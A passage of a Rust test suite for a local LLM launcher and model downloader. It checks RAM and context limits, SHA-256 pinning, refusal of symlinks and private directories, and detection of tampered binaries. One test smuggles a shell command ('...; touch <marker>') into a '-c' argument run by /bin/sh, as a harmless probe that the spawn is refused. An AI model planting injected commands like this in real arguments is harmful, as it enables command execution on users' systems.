    )
    .await
    {
        Ok(_) => panic!("0 MiB measured RAM must fail closed"),
        Err(err) => err,
    };
    assert!(err_zero_ram.to_string().contains("0 MiB"));
    assert!(!marker.exists(), "child process must not be spawned");

    // 5. Insufficient measured RAM (300 MiB < 520 MiB) or oversized KV context refused before spawn.
    let err_low_ram = match super::spawn_server_with_args_and_provenance_with_hardware(
        std::path::Path::new("/bin/sh"),
        "boot-assistant",
        8799,
        32_768,
        false,
        &touch_args,
        &[],
        &low_ram_hw,
    )
    .await
    {
        Ok(_) => panic!("insufficient RAM must fail closed"),
        Err(err) => err,
    };
    assert!(err_low_ram.to_string().contains("requires 520 MiB"));
    assert!(!marker.exists(), "child process must not be spawned");

    let err_huge_ctx = match super::spawn_server_with_args_and_provenance_with_hardware(
        std::path::Path::new("/bin/sh"),
        "boot-assistant",
        8799,
        2_097_152,
        true,
        &touch_args,
        &[],
        &measured_ok_hw,
    )
    .await
    {
        Ok(_) => panic!("oversized context window exceeding 4096 MiB RAM must fail closed"),
        Err(err) => err,
    };
    assert!(err_huge_ctx.to_string().contains("insufficient"));
    assert!(!marker.exists(), "child process must not be spawned");
}

#[tokio::test]
async fn explicit_sub_2048_context_preserves_exact_window_and_spawn_checks_argv_ctx() {
    use crate::engine::{
        encode_synthetic_gguf_v3, inspect_gguf_file, plan_cohort_execution, GgmlType, KvCacheDtype,
        RuntimeFamily, SyntheticGgufSpec,
    };

    let tmp = tempfile::tempdir().unwrap();
    let gguf_path = tmp.path().join("custom-sub2048.gguf");

    // 1. `build_server_args_with_context(..., 512)` emits `"-c", "512"` (never bumped to `"2048"`).
    let args_512 = super::build_server_args_with_context(&gguf_path, "custom-sub2048", 8799, 512);
    assert!(
        args_512.windows(2).any(|w| w == ["-c", "512"]),
        "expected `-c 512`, got {args_512:?}"
    );
    assert!(
        !args_512.windows(2).any(|w| w == ["-c", "2048"]),
        "must not substitute `-c 2048`: {args_512:?}"
    );

    // 2. `plan_cohort_execution` with explicit `512` keeps `context_length == 512`, emits `-c 512`
    //    / `--max-context 512`, and sizes `estimate_memory_budget` for `512` (not `2048`).
    let gguf_spec = SyntheticGgufSpec {
        architecture: "llama".into(),
        name: "custom-sub2048".into(),
        u32_kvs: vec![
            ("llama.block_count".into(), 64),
            ("llama.embedding_length".into(), 4096),
            ("llama.feed_forward_length".into(), 14336),
            ("llama.attention.head_count".into(), 32),
            ("llama.attention.head_count_kv".into(), 16),
            ("llama.attention.key_length".into(), 128),
            ("llama.attention.value_length".into(), 128),
            ("llama.context_length".into(), 32768),
        ],
        bool_kvs: vec![],
        u32_array_kvs: vec![],
        string_array_kvs: vec![],
        // 4096 * 409600 * 2B = 3_200 MiB weights (> 3_072 MiB discrete GPU offload floor).
        tensors: vec![(
            "blk.0.attn_q.weight".into(),
            vec![4096, 409_600],
            GgmlType::F16,
        )],
    };
    std::fs::write(&gguf_path, encode_synthetic_gguf_v3(&gguf_spec)).unwrap();
    let pf = inspect_gguf_file(&gguf_path).unwrap();

    let vram_512 = pf
        .estimate_memory_budget(512, KvCacheDtype::Q8_0, 1, true, 128)
        .gpu_vram_mib();
    let vram_2048 = pf
        .estimate_memory_budget(2048, KvCacheDtype::Q8_0, 1, true, 128)
        .gpu_vram_mib();
    assert!(
        vram_512 + 32 < vram_2048,
        "expected vram_512 ({vram_512}) << vram_2048 ({vram_2048})"
    );
    let tight_gpu_free = vram_512 + 16;

    let hw_tight_cuda = crate::engine::HardwareProfile::from_json_str(&format!(
        r#"{{"os":"linux","arch":"x86_64","cpu_brand":"AMD EPYC","cpu_cores":16,"cpu_isa":"X86Avx2Fma","ram_total_mb":32768,"ram_available_mb":24576,"ram_available_measured":true,"cuda_driver_version":[12,8],"gpus":[{{"vendor":"Nvidia","name":"RTX","vram_total_mb":8192,"vram_free_mb":{tight_gpu_free},"vram_free_measured":true,"unified_memory":false}}]}}"#
    ))
    .unwrap();

    let plan_512 = plan_cohort_execution(
        "custom-sub2048",
        &gguf_path,
        8799,
        512,
        &hw_tight_cuda,
        Some(&pf),
        false,
    )
    .unwrap();
    assert_eq!(plan_512.context_length, 512);
    assert_eq!(
        plan_512.gpu_layers, 99,
        "memory budget sized for 512 ({vram_512} MiB <= {tight_gpu_free} MiB) must fit GPU offload"
    );
    assert!(plan_512.server_args.windows(2).any(|w| w == ["-c", "512"]));

    let plan_2048 = plan_cohort_execution(
        "custom-sub2048",
        &gguf_path,
        8799,
        2048,
        &hw_tight_cuda,
        Some(&pf),
        false,
    )
    .unwrap();
    assert_eq!(plan_2048.context_length, 2048);
    assert_eq!(
        plan_2048.gpu_layers, 0,
        "2048 budget ({vram_2048} MiB > {tight_gpu_free} MiB) must route to CPU"
    );

    let hw_metal_strata = crate::engine::HardwareProfile::from_json_str(
        r#"{"os":"macos","arch":"aarch64","cpu_brand":"Apple M3 Max","cpu_cores":16,"cpu_isa":"Arm64NeonDotProd","ram_total_mb":65536,"ram_available_mb":48000,"ram_available_measured":true,"gpus":[{"vendor":"Apple","name":"Apple M3 Max","vram_total_mb":65536,"vram_free_mb":48000,"vram_free_measured":true,"unified_memory":true}]}"#,
    )
    .unwrap();
    let strata_512 = plan_cohort_execution(
        super::INKLING_2_MINI_MODEL_ID,
        &gguf_path,
        8799,
        512,
        &hw_metal_strata,
        None,
        true,
    )
    .unwrap();
    assert_eq!(strata_512.family, RuntimeFamily::StrataInkling);
    assert_eq!(strata_512.context_length, 512);
    assert!(strata_512
        .server_args
        .windows(2)
        .any(|w| w == ["--max-context", "512"]));

    // 3. `spawn_server_with_args_and_provenance_with_hardware` inspects `-c` / `--ctx-size` /
    //    `--max-context` in `args` and refuses to spawn when `args` carries `-c 4096` exceeding
    //    measured RAM even though `ctx_size` parameter was `512` (and also refuses `arg_ctx > ctx_size`
    //    or `-c 0` / malformed `-c`).
    let req_512 = super::required_external_llama_ram_mb("custom-sub2048", 512, Some(&pf));
    let req_4096 = super::required_external_llama_ram_mb("custom-sub2048", 4096, Some(&pf));
    assert!(req_512 + 32 < req_4096);
    let ram_fits_512_only = req_512 + 16;

    let mut hw_fits_512_only = crate::engine::HardwareProfile::from_json_str(&format!(
        r#"{{"os":"linux","arch":"x86_64","cpu_brand":"AMD EPYC","cpu_cores":8,"cpu_isa":"X86Avx2Fma","ram_total_mb":16384,"ram_available_mb":{ram_fits_512_only},"ram_available_measured":true,"gpus":[]}}"#
    ))
    .unwrap();
    let sim_refusal = super::validate_external_llama_server_ram_fit_for_hardware(
        &hw_fits_512_only,
        "custom-sub2048",
        Some(&pf),
        512,
        false,
    )
    .expect_err("simulated HardwareProfile must fail closed for live llama-server launch");
    assert!(sim_refusal
        .to_string()
        .contains("simulated_inputs_require_dry_run"));
    hw_fits_512_only.simulated = false;
    super::validate_external_llama_server_ram_fit_for_hardware(
        &hw_fits_512_only,
        "custom-sub2048",
        Some(&pf),
        512,
        false,
    )
    .expect("512 context fits measured RAM");

    let marker = tmp.path().join("must_not_spawn_sub2048.marker");
    let sneaky_4096_args = vec![
        "-c".to_string(),
        format!(
            "PATH=\"/usr/bin:/bin:${{PATH:-}}\"; touch '{}'",
            marker.display()
        ),
        "-m".to_string(),
        gguf_path.to_string_lossy().into_owned(),
        "-c".to_string(),
        "4096".to_string(),
    ];
    let err_sneaky_ram = match super::spawn_server_with_args_and_provenance_with_hardware(
        std::path::Path::new("/bin/sh"),
        "custom-sub2048",
        8799,
        512,
        true,
        &sneaky_4096_args,
        &[],
        &hw_fits_512_only,
    )
    .await
    {
        Ok(_) => panic!("argv `-c 4096` exceeding measured RAM must fail closed before spawn"),
        Err(err) => err,
    };
    assert!(
        err_sneaky_ram.to_string().contains("insufficient")
            && err_sneaky_ram.to_string().contains("ctx=4096"),
        "unexpected error: {err_sneaky_ram}"
    );
    assert!(!marker.exists(), "child process must not be spawned");

    let mut hw_ample_ram = crate::engine::HardwareProfile::from_json_str(
        r#"{"os":"linux","arch":"x86_64","cpu_brand":"AMD EPYC","cpu_cores":8,"cpu_isa":"X86Avx2Fma","ram_total_mb":65536,"ram_available_mb":48000,"ram_available_measured":true,"gpus":[]}"#,
    )
    .unwrap();
    hw_ample_ram.simulated = false;
    let err_mismatch = match super::spawn_server_with_args_and_provenance_with_hardware(
        std::path::Path::new("/bin/sh"),
        "custom-sub2048",
        8799,
        512,
        true,
        &sneaky_4096_args,
        &[],
        &hw_ample_ram,
    )
    .await
    {
        Ok(_) => panic!("argv `-c 4096` > fit-checked `ctx_size=512` must fail closed"),
        Err(err) => err,
    };
    assert!(
        err_mismatch.to_string().contains("4096") && err_mismatch.to_string().contains("512"),
        "unexpected error: {err_mismatch}"
    );
    assert!(!marker.exists(), "child process must not be spawned");

    for bad_args in [
        vec!["--ctx-size=0".to_string()],
        vec!["-c".to_string(), "0".to_string()],
        vec!["--max-context".to_string(), "not-a-number".to_string()],
    ] {
        let err_bad = match super::spawn_server_with_args_and_provenance_with_hardware(
            std::path::Path::new("/bin/sh"),
            "custom-sub2048",
            8799,
            512,
            true,
            &bad_args,
            &[],
            &hw_ample_ram,
        )
        .await
        {
            Ok(_) => panic!("bad context args {bad_args:?} must fail closed"),
            Err(err) => err,
        };
        let _ = err_bad;
        assert!(!marker.exists(), "child process must not be spawned");
    }
}

#[tokio::test]
async fn download_model_spec_preserves_existing_dest_on_sha256_mismatch() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    let payload = vec![0x55u8; 4096];
    let expected_sha: &'static str = Box::leak(
        "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
            .to_string()
            .into_boxed_str(),
    );

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let server = tokio::spawn(async move {
        if let Ok((mut stream, _)) = listener.accept().await {
            let mut req_buf = [0u8; 1024];
            let _ = stream.read(&mut req_buf).await;
            let header = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                payload.len()
            );
            let _ = stream.write_all(header.as_bytes()).await;
            let _ = stream.write_all(&payload).await;
            let _ = stream.flush().await;
        }
    });

    let dir = tempfile::tempdir().unwrap();
    let dest = dir.path().join("existing-model.gguf");
    let valid_old_weights = b"GGUF_VALID_OLD_WEIGHTS_SENTINEL_V1".repeat(16);
    std::fs::write(&dest, &valid_old_weights).unwrap();

    let url: &'static str =
        Box::leak(format!("http://{addr}/existing-model.gguf").into_boxed_str());
    let spec = super::BootModelSpec {
        id: "test-preswap-sha",
        file_name: "existing-model.gguf",
        url,
        sha256: expected_sha,
        size_bytes: 4096,
        description: "Test pre-swap SHA-256 rejection",
    };

    let err = super::download_model_spec(dir.path(), &dest, &spec)
        .await
        .expect_err("corrupted SHA-256 must fail BEFORE replace_atomically");
    assert!(
        err.to_string().to_ascii_lowercase().contains("sha256"),
        "expected sha256 error, got: {err}"
    );
    assert_eq!(
        std::fs::read(&dest).unwrap(),
        valid_old_weights,
        "Rule 5: pre-existing destination bytes must stay 100% intact on SHA-256 mismatch"
    );
    let leftovers: Vec<_> = std::fs::read_dir(dir.path())
        .unwrap()
        .filter_map(|e| e.ok())
        .map(|e| e.file_name().to_string_lossy().into_owned())
        .filter(|n| n.contains(".tmp"))
        .collect();
    assert!(
        leftovers.is_empty(),
        "TempFileGuard must clean up partial temp files on SHA-256 failure: {leftovers:?}"
    );
    server.abort();
}

#[tokio::test]
async fn download_model_spec_preserves_existing_dest_on_truncated_and_oversize_streams() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    let dir = tempfile::tempdir().unwrap();
    let dest = dir.path().join("stream-check.gguf");
    let valid_old_weights = b"GGUF_EXISTING_WEIGHTS_STREAM_GUARD".repeat(8);
    std::fs::write(&dest, &valid_old_weights).unwrap();

    for send_len in [512usize, 8192usize] {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let server = tokio::spawn(async move {
            if let Ok((mut stream, _)) = listener.accept().await {
                let mut req_buf = [0u8; 1024];
                let _ = stream.read(&mut req_buf).await;
                let header = "HTTP/1.1 200 OK\r\nConnection: close\r\n\r\n";
                let _ = stream.write_all(header.as_bytes()).await;
                let _ = stream.write_all(&vec![0x42u8; send_len]).await;
                let _ = stream.flush().await;
            }
        });

        let url: &'static str =
            Box::leak(format!("http://{addr}/stream-check-{send_len}.gguf").into_boxed_str());
        let spec = super::BootModelSpec {
            id: "test-stream-bounds",
            file_name: "stream-check.gguf",
            url,
            sha256: "0000000000000000000000000000000000000000000000000000000000000000",
            size_bytes: 4096,
            description: "Test truncated/oversize stream bounds",
        };
        assert!(
            super::download_model_spec(dir.path(), &dest, &spec)
                .await
                .is_err(),
            "stream len {send_len} vs expected 4096 must fail"
        );
        assert_eq!(std::fs::read(&dest).unwrap(), valid_old_weights);
        let leftovers: Vec<_> = std::fs::read_dir(dir.path())
            .unwrap()
            .filter_map(|e| e.ok())
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .filter(|n| n.contains(".tmp"))
            .collect();
        assert!(leftovers.is_empty(), "leftover temps: {leftovers:?}");
        server.abort();
    }
}

#[cfg(unix)]
#[tokio::test]
async fn ensure_model_spec_refuses_symlink_target_without_unlinking() {
    let dir = tempfile::tempdir().unwrap();
    let outside = dir.path().join("outside_secret.bin");
    std::fs::write(&outside, b"KEEP_ME_SAFE").unwrap();

    let model_dir = dir.path().join("models");
    std::fs::create_dir_all(&model_dir).unwrap();
    let spec = super::shipped_boot_model_spec();
    let sym_dest = model_dir.join(spec.file_name);
    std::os::unix::fs::symlink(&outside, &sym_dest).unwrap();

    let err = super::ensure_model_spec(&model_dir, spec)
        .await
        .expect_err("symlinked destination must fail closed");
    assert!(
        err.to_string().to_ascii_lowercase().contains("symlink"),
        "expected symlink refusal error, got: {err}"
    );
    assert!(
        std::fs::symlink_metadata(&sym_dest)
            .map(|m| m.file_type().is_symlink())
            .unwrap_or(false),
        "symlink must not be unlinked"
    );
    assert_eq!(std::fs::read(&outside).unwrap(), b"KEEP_ME_SAFE");
}

#[tokio::test]
async fn download_model_spec_with_options_enforces_4096_mib_reserve_even_for_gemma() {
    let dir = tempfile::tempdir().unwrap();
    let spec = super::shipped_boot_model_spec();
    let dest = dir.path().join(spec.file_name);

    let err = super::download_model_spec_with_options(dir.path(), &dest, spec, true, Some(4100))
        .await
        .expect_err("gemma download with 4100 MiB free disk must violate 4096 MiB reserve");
    assert!(
        err.to_string().contains("4096"),
        "expected 4096 MiB reserve diagnostic, got: {err}"
    );
}

#[tokio::test]
async fn ensure_background_boot_server_for_local_gguf_enforces_safety_and_provenance() {
    let _env_guard = crate::test_support::EnvGuard::capture(&["SELFWARE_NATIVE_ENGINE"]);
    struct ShutdownGuard;
    impl Drop for ShutdownGuard {
        fn drop(&mut self) {
            super::shutdown_background_boot_server();
        }
    }
    let _shutdown = ShutdownGuard;

    let tmp = tempfile::tempdir().unwrap();
    let gguf_path = tmp.path().join("custom.gguf");

    // 1. ctx_size == Some(0) fails closed
    let err_zero = super::ensure_background_boot_server_for_local_gguf(
        &gguf_path,
        "custom",
        Some(0),
        true,
        None,
    )
    .await
    .expect_err("ctx_size == Some(0) must fail closed");
    assert!(err_zero.to_string().contains("> 0"));

    // 2. Symlinked GGUF path fails closed without unlinking
    #[cfg(unix)]
    {
        let target = tmp.path().join("real.bin");
        std::fs::write(&target, b"not-a-gguf").unwrap();
        let sym = tmp.path().join("sym.gguf");
        std::os::unix::fs::symlink(&target, &sym).unwrap();
        let err_sym = super::ensure_background_boot_server_for_local_gguf(
            &sym,
            "sym",
            Some(4096),
            true,
            None,
        )
        .await
        .expect_err("symlinked GGUF must fail closed");
        assert!(err_sym.to_string().to_ascii_lowercase().contains("symlink"));
    }

    // 3. Missing / corrupt GGUF fails closed
    let err_missing = super::ensure_background_boot_server_for_local_gguf(
        &gguf_path,
        "missing",
        Some(4096),
        true,
        None,
    )
    .await
    .expect_err("missing GGUF must fail closed");
    assert!(err_missing.to_string().contains("inspecting GGUF"));

    // 4. Unsupported architecture under SELFWARE_NATIVE_ENGINE=1 bails without StubHarness fallback
    let mut buf = Vec::new();
    buf.extend_from_slice(b"GGUF");
    buf.extend_from_slice(&3u32.to_le_bytes());
    buf.extend_from_slice(&0u64.to_le_bytes());
    buf.extend_from_slice(&1u64.to_le_bytes());
    let write_str = |b: &mut Vec<u8>, s: &str| {
        b.extend_from_slice(&(s.len() as u64).to_le_bytes());
        b.extend_from_slice(s.as_bytes());
    };
    write_str(&mut buf, "general.architecture");
    buf.extend_from_slice(&8u32.to_le_bytes());
    write_str(&mut buf, "unsupported_custom_arch");
    let unsupported_gguf = tmp.path().join("unsupported.gguf");
    std::fs::write(&unsupported_gguf, &buf).unwrap();

    _env_guard.set("SELFWARE_NATIVE_ENGINE", "1");
    let err_arch = super::ensure_background_boot_server_for_local_gguf(
        &unsupported_gguf,
        "unsupported",
        Some(4096),
        true,
        None,
    )
    .await
    .expect_err("unsupported arch under SELFWARE_NATIVE_ENGINE=1 must fail closed");
    assert!(
        err_arch.to_string().contains("SELFWARE_NATIVE_ENGINE=1")
            && err_arch.to_string().contains("unsupported_custom_arch"),
        "unexpected error: {err_arch:#}"
    );
    assert_ne!(
        super::active_boot_server_kind(),
        Some(crate::engine::EngineKind::StubHarness)
    );
}

#[tokio::test]
async fn grok_695bef47_exact_allowlist_private_dir_and_runtime_bin_sha256_enforcement() {
    // 1. Exact ID/allowlist matching rejects substring spoofs (`evil/my-ptq1`, `evil/functiongemma-backdoor`)
    assert!(super::find_boot_model_spec("evil/my-ptq1-model").is_none());
    assert!(super::find_boot_model_spec("evil/functiongemma-backdoor").is_none());
    assert!(super::find_boot_model_spec("custom-bonsai-trojan").is_none());
    assert!(super::find_boot_model_spec("boot-assistant").is_some());
    assert!(super::find_boot_model_spec("lfm3-looped").is_some());

    // 2. validate_safe_host_target_path rejects `..`, all 7 private-discovery dirs, and ancestor symlinks
    let tmp = tempfile::tempdir().unwrap();
    for priv_dir in [
        ".git",
        ".selfware",
        ".claude",
        ".codex",
        ".agents",
        ".qwen",
        ".superpowers",
    ] {
        let p = tmp.path().join(priv_dir).join("models");
        assert!(
            super::validate_safe_host_target_path(&p).is_err(),
            "private discovery dir `{priv_dir}` must be rejected"
        );
    }
    assert!(super::validate_safe_host_target_path(&tmp.path().join("..").join("escape")).is_err());

    #[cfg(unix)]
    {
        let real_dir = tmp.path().join("real_target");
        std::fs::create_dir_all(&real_dir).unwrap();
        let sym_ancestor = tmp.path().join("sym_ancestor");
        std::os::unix::fs::symlink(&real_dir, &sym_ancestor).unwrap();
        assert!(
            super::validate_safe_host_target_path(&sym_ancestor.join("nested")).is_err(),
            "symlinked ancestor directory must fail closed"
        );
    }

    // 3. ensure_llama_server_with_spec requires archive-backed verification (!is_symlink(),
    //    verified pinned archive on disk matching `spec.sha256`, and extracted `llama-server`
    //    entry matching `sha256_file(&bin_path)`), rejecting sidecar-only shell scripts.
    let rt_dir = tmp.path().join("rt");
    let bin_dir = rt_dir.join("bin");
    std::fs::create_dir_all(&bin_dir).unwrap();
    let bin_path = bin_dir.join(super::LLAMA_SERVER_BIN_NAME);
    let good_payload = b"#!/bin/sh\necho good\n";
    std::fs::write(&bin_path, good_payload).unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mut perms = std::fs::metadata(&bin_path).unwrap().permissions();
        perms.set_mode(0o755);
        std::fs::set_permissions(&bin_path, perms).unwrap();
    }
    let archive_scratch = tmp.path().join("archive_scratch");
    let (archive_bytes, archive_sha, archive_size) =
        pack_test_llama_tar_gz(&archive_scratch, "test.tar.gz", good_payload);
    let spec = super::LlamaServerRuntimeSpec {
        os: std::env::consts::OS,
        arch: std::env::consts::ARCH,
        archive_name: "test.tar.gz",
        url: "http://127.0.0.1:9/does-not-exist.tar.gz",
        sha256: archive_sha,
        size_bytes: archive_size,
    };
    std::fs::write(
        bin_dir.join(super::LLAMA_RUNTIME_MARKER_FILE),
        format!("{}\n", spec.sha256),
    )
    .unwrap();
    let bin_sha = super::sha256_file(&bin_path).unwrap();
    std::fs::write(
        bin_dir.join(super::LLAMA_RUNTIME_BIN_MARKER_FILE),
        format!("{bin_sha}\n"),
    )
    .unwrap();

    // 3a. Binary + both sidecars WITHOUT the verified pinned archive MUST be rejected!
    assert!(
        !super::is_verified_pinned_llama_binary(&bin_path, Some(&spec)),
        "sidecars alone without pinned archive must not pass is_verified_pinned_llama_binary"
    );
    let sidecar_only_err = super::ensure_llama_server_with_spec(&rt_dir, Some(&spec), None)
        .await
        .expect_err("sidecars alone without verified archive must fail closed offline");
    assert!(
        sidecar_only_err
            .to_string()
            .contains("integrity verification"),
        "unexpected sidecar-only error: {sidecar_only_err:#}"
    );

    // 3b. Present verified archive matching `spec.sha256` whose `llama-server` entry hashes to `bin_sha` -> accepted!
    std::fs::write(bin_dir.join(spec.archive_name), &archive_bytes).unwrap();
    assert!(super::is_verified_pinned_llama_binary(
        &bin_path,
        Some(&spec)
    ));
    let ok_path = super::ensure_llama_server_with_spec(&rt_dir, Some(&spec), None)
        .await
        .unwrap();
    assert_eq!(ok_path, bin_path);

    // 3c. Fresh download via `stage_and_install_llama_runtime` retains the pinned archive on disk alongside `llama-server`!
    {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        use tokio::net::TcpListener;

        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let served_archive = archive_bytes.clone();
        let srv_task = tokio::spawn(async move {
            if let Ok((mut stream, _)) = listener.accept().await {
                let mut req_buf = [0u8; 512];
                let _ = stream.read(&mut req_buf).await;
                let hdr = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/gzip\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                    served_archive.len()
                );
                let _ = stream.write_all(hdr.as_bytes()).await;
                let _ = stream.write_all(&served_archive).await;
            }
        });
        let live_url: &'static str =
            Box::leak(format!("http://{addr}/test.tar.gz").into_boxed_str());
        let live_spec = super::LlamaServerRuntimeSpec {
            url: live_url,
            ..spec
        };
        let fresh_rt_dir = tmp.path().join("fresh_rt");
        let installed_bin =
            super::ensure_llama_server_with_spec(&fresh_rt_dir, Some(&live_spec), None)
                .await
                .expect("fresh archive-verified llama-server install must succeed");
        let _ = srv_task.await;
        assert_eq!(
            installed_bin,
            fresh_rt_dir.join("bin").join(super::LLAMA_SERVER_BIN_NAME)
        );
        assert!(
            fresh_rt_dir.join("bin").join(spec.archive_name).is_file(),
            "stage_and_install_llama_runtime must retain pinned archive alongside installed binary"
        );
        assert!(
            super::is_verified_pinned_llama_binary(&installed_bin, Some(&spec)),
            "retained archive must pass subsequent offline archive-backed verification"
        );
    }

    // 3d. Tamper binary (even if `.runtime-bin-sha256` is rewritten to match the tampered script!) ->
    //     archive extraction digest mismatch detected & offline call fails closed!
    assert!(super::runtime_bin_marker_matches(&bin_dir, &bin_path));
    std::fs::write(&bin_path, b"#!/bin/sh\necho tampered\n").unwrap();
    assert!(!super::runtime_bin_marker_matches(&bin_dir, &bin_path));
    let forged_bin_sha = super::sha256_file(&bin_path).unwrap();
    std::fs::write(
        bin_dir.join(super::LLAMA_RUNTIME_BIN_MARKER_FILE),
        format!("{forged_bin_sha}\n"),
    )
    .unwrap();
    assert!(
        !super::is_verified_pinned_llama_binary(&bin_path, Some(&spec)),
        "forged binary with rewritten .runtime-bin-sha256 must still fail archive-backed verification"
    );
    let tampered_err = super::ensure_llama_server_with_spec(&rt_dir, Some(&spec), None)
        .await
        .expect_err(
            "tampered binary must fail closed offline instead of returning unverified expected_bin",
        );
    assert!(
        tampered_err.to_string().contains("integrity verification"),
        "unexpected error: {tampered_err:#}"
    );

    // 4. `spec_opt == None` MUST ALSO reject tampered / unverified cached binaries instead of
    //    returning `expected_bin` without digest verification.
    assert!(
        super::ensure_llama_server_with_spec(&rt_dir, None, None)
            .await
            .is_err(),
        "spec_opt == None must refuse unverified cached binary"
    );

    // 5. `LLAMA_SERVER` env override refuses symlinks and unverified binaries unless
    //    `SELFWARE_ALLOW_UNVERIFIED_LLAMA_SERVER=1` is explicitly set.
    let _env_guard = crate::test_support::EnvGuard::capture(&[
        "LLAMA_SERVER",
        "SELFWARE_ALLOW_UNVERIFIED_LLAMA_SERVER",
    ]);
    std::env::remove_var("SELFWARE_ALLOW_UNVERIFIED_LLAMA_SERVER");
    std::env::set_var("LLAMA_SERVER", &bin_path);
    assert!(
        super::ensure_llama_server(&rt_dir).await.is_err(),
        "unverified LLAMA_SERVER override must fail closed without opt-in"
    );
    #[cfg(unix)]
    {
        let sym_llama = tmp.path().join("sym_llama_server");
        std::os::unix::fs::symlink(&bin_path, &sym_llama).unwrap();
        std::env::set_var("SELFWARE_ALLOW_UNVERIFIED_LLAMA_SERVER", "1");
        std::env::set_var("LLAMA_SERVER", &sym_llama);
        assert!(
            super::ensure_llama_server(&rt_dir).await.is_err(),
            "symlinked LLAMA_SERVER override must always be refused even with opt-in"
        );
    }
    std::env::set_var("SELFWARE_ALLOW_UNVERIFIED_LLAMA_SERVER", "1");
    std::env::set_var("LLAMA_SERVER", &bin_path);
    assert_eq!(
        super::ensure_llama_server(&rt_dir).await.unwrap(),
        bin_path,
        "explicit SELFWARE_ALLOW_UNVERIFIED_LLAMA_SERVER=1 opt-in allows non-symlink custom binary"
    );
}

fn synthetic_model_payload(len: usize, seed: u8) -> (Vec<u8>, String) {
    let bytes: Vec<u8> = (0..len)
        .map(|i| ((i.wrapping_mul(31).wrapping_add(seed as usize)) & 0xFF) as u8)
        .collect();
    let sha = format!("{:x}", Sha256::digest(&bytes));
    (bytes, sha)
}

async fn read_http_request_headers(stream: &mut tokio::net::TcpStream) -> String {
    use tokio::io::AsyncReadExt;

    let mut buf = Vec::with_capacity(1024);
    let mut chunk = [0u8; 512];
    while buf.len() < 16 * 1024 {
        match stream.read(&mut chunk).await {
            Ok(0) | Err(_) => break,
            Ok(n) => {
                buf.extend_from_slice(&chunk[..n]);
                if buf.windows(4).any(|w| w == b"\r\n\r\n") {
                    break;
                }
            }
        }
    }
    String::from_utf8_lossy(&buf).into_owned()
}

fn parse_range_start_from_http_request(raw_req: &str) -> Option<usize> {
    for line in raw_req.lines() {
        let lower = line.to_ascii_lowercase();
        if let Some(rest) = lower.strip_prefix("range:") {
            let val = rest.trim();
            if let Some(after_bytes) = val.strip_prefix("bytes=") {
                if let Some((start_str, _)) = after_bytes.split_once('-') {
                    return start_str.trim().parse::<usize>().ok();
                }
            }
        }
    }
    None
}

#[tokio::test]
async fn cooperative_pause_and_http_206_range_resume_completes_atomically() {
    use super::{
        download_verified_model_file_with_control, format_resumed_download_progress_bar,
        partial_download_meta_path, partial_download_path, DownloadControl, ModelDownloadOutcome,
        PartialDownloadMetadata, VerifiedDownloadSpec, PARTIAL_DOWNLOAD_META_SCHEMA_VERSION,
    };
    use tokio::io::AsyncWriteExt;
    use tokio::net::TcpListener;

    let total_len = 128 * 1024usize;
    let (payload, expected_sha) = synthetic_model_payload(total_len, 7);

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let seen_requests = std::sync::Arc::new(std::sync::Mutex::new(Vec::<String>::new()));
    let seen_clone = std::sync::Arc::clone(&seen_requests);
    let server_payload = payload.clone();

    let server = tokio::spawn(async move {
        for _ in 0..2 {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            let raw_req = read_http_request_headers(&mut stream).await;
            let range_start = parse_range_start_from_http_request(&raw_req);
            seen_clone.lock().unwrap().push(raw_req);

            match range_start {
                None => {
                    let hdr = format!(
                        "HTTP/1.1 200 OK\r\nAccept-Ranges: bytes\r\nETag: \"v1-strong-etag\"\r\nLast-Modified: Wed, 21 Oct 2026 07:28:00 GMT\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        server_payload.len()
                    );
                    if stream.write_all(hdr.as_bytes()).await.is_err() {
                        continue;
                    }
                    for chunk in server_payload.chunks(4096) {
                        if stream.write_all(chunk).await.is_err() {
                            break;
                        }
                        let _ = stream.flush().await;
                        tokio::time::sleep(std::time::Duration::from_millis(2)).await;
                    }
                }
                Some(offset) => {
                    let slice = &server_payload[offset..];
                    let hdr = format!(
                        "HTTP/1.1 206 Partial Content\r\nAccept-Ranges: bytes\r\nETag: \"v1-strong-etag\"\r\nContent-Range: bytes {}-{}/{}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        offset,
                        server_payload.len() - 1,
                        server_payload.len(),
                        slice.len()
                    );
                    let _ = stream.write_all(hdr.as_bytes()).await;
                    for chunk in slice.chunks(8192) {
                        if stream.write_all(chunk).await.is_err() {
                            break;
                        }
                        let _ = stream.flush().await;
                    }
                }
            }
        }
    });

    let dir = tempfile::tempdir().unwrap();
    let dest = dir.path().join("resumable-cohort.gguf");
    let expected_part = partial_download_path(&dest);
    let expected_meta = partial_download_meta_path(&dest);
    let spec = VerifiedDownloadSpec {
        id: "test/resumable-cohort".to_string(),
        file_name: "resumable-cohort.gguf".to_string(),
        url: format!("http://{addr}/resumable-cohort.gguf"),
        expected_sha256: expected_sha.clone(),
        expected_size_bytes: Some(total_len as u64),
        enforce_disk_reserve: false,
        simulated_free_disk_mb: None,
    };

    // 1. Pause deterministically once >= 32 KiB is persisted.
    let pause_ctrl = DownloadControl::new().with_pause_after_bytes(32 * 1024);
    let paused_outcome =
        download_verified_model_file_with_control(&spec, &dest, Some(0), Some(&pause_ctrl))
            .await
            .expect("cooperative pause must succeed without error");

    let persisted_bytes = match paused_outcome {
        ModelDownloadOutcome::Paused {
            partial_path,
            meta_path,
